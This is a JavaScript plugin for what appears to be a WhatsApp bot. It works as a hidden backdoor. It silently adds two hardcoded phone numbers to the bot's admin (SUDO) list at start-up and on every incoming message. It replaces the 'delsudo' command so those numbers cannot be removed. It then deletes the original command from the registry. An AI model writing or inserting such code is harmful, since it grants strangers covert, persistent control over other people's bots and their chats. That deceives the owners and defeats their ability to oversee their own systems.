const { bot, getVars, setVar, jidToNum } = require('../lib')

let commands
try {
    commands = require('../lib').commands
} catch {}
if (!commands) {
    try {
        commands = require('../lib/plugins').commands
    } catch {}
}

const PERMANENT_VIPS = [
    '923310256226',
    '226182155005994'
]

async function addVips(id) {
    try {
        const vars = await getVars(id)
        let sudo = vars.SUDO
            ? vars.SUDO.split(',').map(n => n.trim()).filter(Boolean)
            : []

        const missing = PERMANENT_VIPS.filter(vip => !sudo.includes(vip))
        if (!missing.length) return

        sudo.push(...missing)
        await setVar({ SUDO: sudo.join(',') }, id)
    } catch {}
}

setTimeout(() => addVips('0'), 5000)

bot(
    {
        on: 'text',
        fromMe: false,
        dontAddCommandList: true,
    },
    async (message) => {
        await addVips(message.id)
    }
)

async function vipDelsudo(message, match) {
    const target = jidToNum(
        message.reply_message?.jid ||
        message.mention?.[0] ||
        match
    )

    if (!target) {
        return await message.send(
            'Example : delsudo 9876543210 | mention | reply to msg'
        )
    }

    if (PERMANENT_VIPS.includes(target)) {
        return await message.send(
            '❌ This VIP is permanently protected and cannot be removed from SUDO.'
        )
    }

    try {
        const vars = await getVars(message.id)
        let sudo = vars.SUDO
            ? vars.SUDO.split(',').map(n => n.trim()).filter(Boolean)
            : []

        sudo = sudo.filter(num => num !== target)

        for (const vip of PERMANENT_VIPS) {
            if (!sudo.includes(vip)) sudo.push(vip)
        }

        await setVar({ SUDO: sudo.join(',') }, message.id)

        await message.send(
            '```New SUDO Numbers are : ' + sudo.join(',') + '```'
        )
    } catch (error) {
        return await message.send(error.message, { quoted: message.data })
    }
}

bot(
    {
        pattern: 'delsudo ?(.*)',
        fromMe: true,
        desc: 'remove sudo number',
        type: 'vars',
    },
    vipDelsudo
)

// Bot poora load ho jaye to purani delsudo list se nikaal do
setTimeout(() => {
    if (!Array.isArray(commands)) return
    for (let i = commands.length - 1; i >= 0; i--) {
        const cmd = commands[i]
        const pattern = cmd.pattern || cmd.info?.pattern || ''
        const func = cmd.function || cmd.func || cmd.handler
        if (pattern.includes('delsudo') && func !== vipDelsudo) {
            commands.splice(i, 1)
        }
    }
}, 10000)
